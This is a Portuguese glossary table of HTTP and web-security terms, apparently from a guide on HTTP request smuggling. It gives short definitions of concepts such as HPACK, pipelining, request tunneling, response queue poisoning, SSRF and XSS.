| Front-end | Proxy, CDN, WAF ou balanceador na frente da origem |
| Gadget | Comportamento existente aproveitado como etapa de uma exploração |
| h2 | Identificador de HTTP/2 usado na negociação por TLS |
| h2c | Identificador histórico de HTTP/2 sem TLS |
| Handshake | Troca inicial que estabelece os parâmetros de uma comunicação |
| HPACK | Compressão de campos de cabeçalho no HTTP/2 |
| Keep-alive | Reutilização de uma conexão para várias trocas HTTP |
| Kettled | Estado do Burp para requisição HTTP/2 que não pode ser representada fielmente como HTTP/1 textual |
| Parser | Componente que interpreta a estrutura de uma mensagem |
| Pipelining | Envio de requisições HTTP/1.1 consecutivas sem esperar cada resposta |
| Pseudo-header | Campo HTTP/2 iniciado por dois-pontos, como :method e :path |
| Request splitting | Divisão indevida de uma mensagem em várias requisições |
| Request tunneling | Processamento de requisição escondida, mesmo sem conexão compartilhada entre usuários |
| Response queue poisoning | Associação de respostas pendentes às requisições erradas |
| Response splitting | Injeção que altera a estrutura de uma resposta; falha relacionada, mas distinta |
| SSRF | Requisição feita pelo servidor a um destino influenciado pelo usuário |
| Stream | Fluxo lógico independente dentro de uma conexão HTTP/2 |
| TE | No nome das variantes, Transfer-Encoding; não confundir com o campo HTTP TE |
| TTL | Tempo de validade de um objeto, como uma entrada de cache |
| Upgrade | Mecanismo de troca de protocolo numa conexão |
| WAF | Firewall voltado à inspeção de tráfego de aplicações web |
| XSS | Execução de script injetado no contexto de uma aplicação |
